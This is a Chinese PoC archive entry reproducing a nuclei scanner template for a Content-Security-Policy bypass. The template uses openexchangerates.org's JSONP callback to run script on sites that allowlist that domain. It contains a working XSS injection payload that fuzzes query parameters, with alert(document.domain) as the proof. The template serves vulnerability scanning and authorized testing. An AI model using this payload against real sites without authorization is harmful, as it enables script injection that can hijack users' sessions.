---
title: 'openexchangerates-csp-bypass: Content-Security-Policy Bypass - OpenExchangeRates'
cve: ''
severity: 中危
type: ''
vendor: ''
product: openexchangerates
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/openexchangerates-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/MvujW8UQC4vmf6g3bwcr5eVjMYjcTDV9JicPAlcI-O99WAS7xaXRi0z_21jxnqX7iOpS6jrVkkX4h7LtsqXmrn1ysRwWjNrYnLOdnfYHSTd9k4uS5DL0NzKBV9n3
references:
- https://s4e.io/tools/openexchangerates-content-security-policy-bypass-scanner
---

# openexchangerates-csp-bypass: Content-Security-Policy Bypass - OpenExchangeRates

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MvujW8UQC4vmf6g3bwcr5eVjMYjcTDV9JicPAlcI-O99WAS7xaXRi0z_21jxnqX7iOpS6jrVkkX4h7LtsqXmrn1ysRwWjNrYnLOdnfYHSTd9k4uS5DL0NzKBV9n3) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：openexchangerates
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: openexchangerates-csp-bypass

info:
  name: Content-Security-Policy Bypass - OpenExchangeRates
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,openexchangerates,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "openexchangerates.org"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: openexchangerates_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://openexchangerates.org/api/latest.json?app_id=4a363014b909486b8f49d967b810a6c3&callback=alert(document.domain)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "openexchangerates_csp_xss == true"
# digest: 4a0a00473045022100aad13214994b1302b5830aa32fba7302b2c2a11b953c31b608fcb48b70041e2f02200201c70f648c90aa4335fa402aa6db5c6d35e2742a4b4d2e2c79f9baf41b4917:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_openexchangerates-csp-bypass-content-security-policy-bypass-openexchangerates.yaml`](../../pocs/2025/2025_openexchangerates-csp-bypass-content-security-policy-bypass-openexchangerates.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/openexchangerates-csp-bypass.yaml
- https://s4e.io/tools/openexchangerates-content-security-policy-bypass-scanner
